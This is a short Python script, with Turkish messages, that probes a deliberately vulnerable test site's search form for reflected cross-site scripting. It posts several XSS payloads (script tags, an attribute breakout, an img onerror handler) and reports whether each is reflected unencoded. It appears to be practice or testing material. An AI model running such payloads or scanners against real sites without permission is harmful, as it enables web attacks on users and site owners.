url = "http://testphp.vulnweb.com/search.php"

payloads = [
     "<script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "XSS_TEST"
]

print(f"Hedef: {url} (Yöntem: POST)\n")

for payload in payloads:

    form_data = {"searchFor": payload }
    response = requests.post(url, data=form_data)

    if payload in response.text:
        print(f"[!] BASARILI! XSS Bulundu. Payload: {payload}")
        print(f"    -> Yontem: POST, Parametre: searchFor")
    elif "&lt;" in response.text:
        print(f"[+] Encode edilmis payload: {payload}")
    else:
        print(f"[-] Basarisiz: {payload}")

print(f"    -> HTTP Status: {response.status_code}")

print("\n--- Bitti ---")
